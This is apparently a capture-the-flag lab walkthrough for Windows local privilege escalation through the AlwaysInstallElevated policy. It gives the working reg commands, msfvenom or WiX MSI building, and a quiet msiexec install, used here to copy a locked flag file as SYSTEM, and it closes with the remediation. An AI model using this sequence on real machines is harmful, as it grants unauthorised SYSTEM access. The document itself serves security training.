# THUNDERDOME — AlwaysInstallElevated Lab — Walkthrough

Spoilers. Try it cold first. You're logged in as the standard user `j.doe`.

---

## 1. Confirm the misconfiguration

`AlwaysInstallElevated` only fires when **both** the machine and the user policy are set
to 1. Check them:

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

The machine half (`HKLM`) is already `0x1` — that's the mistake an admin made. The user
half is yours to own; if it isn't set, set it (you have write access to your own hive):

```cmd
reg add HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1 /f
```

Both at 1 means: **any MSI you install runs as `NT AUTHORITY\SYSTEM`.**

## 2. Prove you can't read the flag yet

```cmd
type C:\loot\flag.txt
```

Access denied — it's locked to SYSTEM and Administrators. You are neither. Yet.

## 3. Build a one-line proof installer

You don't need anything exotic. Make a minimal MSI whose only job is to run a command
that copies the flag somewhere you *can* read it. Use whatever MSI tooling you already
have — for example `msfvenom`'s `msi` output format, or the WiX toolset (`candle` +
`light`) on Windows / `wixl` (msitools) on Linux. The payload is trivial and benign:

```
copy C:\loot\flag.txt C:\Users\Public\proof.txt
```

That's the whole exercise — a file copy. It's only interesting because of *who* runs it.

## 4. Detonate

```cmd
msiexec /quiet /qn /i proof.msi
```

Because `AlwaysInstallElevated` is on, the installer — and your copy command inside it —
runs as SYSTEM. SYSTEM can read `C:\loot\flag.txt`, so your copy succeeds.

## 5. Read the flag and grade

```cmd
type C:\Users\Public\proof.txt
```
```bash
python3 grade.py THD{...}
```

`SYSTEM is yours.` A single registry value handed you the entire box.

---

### What you drilled
- **`AlwaysInstallElevated`** — a policy that lets any user install MSIs as SYSTEM. It is
  a documented local-privesc handoff; it should never be enabled.
- The fix is one line: don't set it (or set both halves to 0). There is no safe use of it
  on a multi-user system.

**WITNESS ME.**
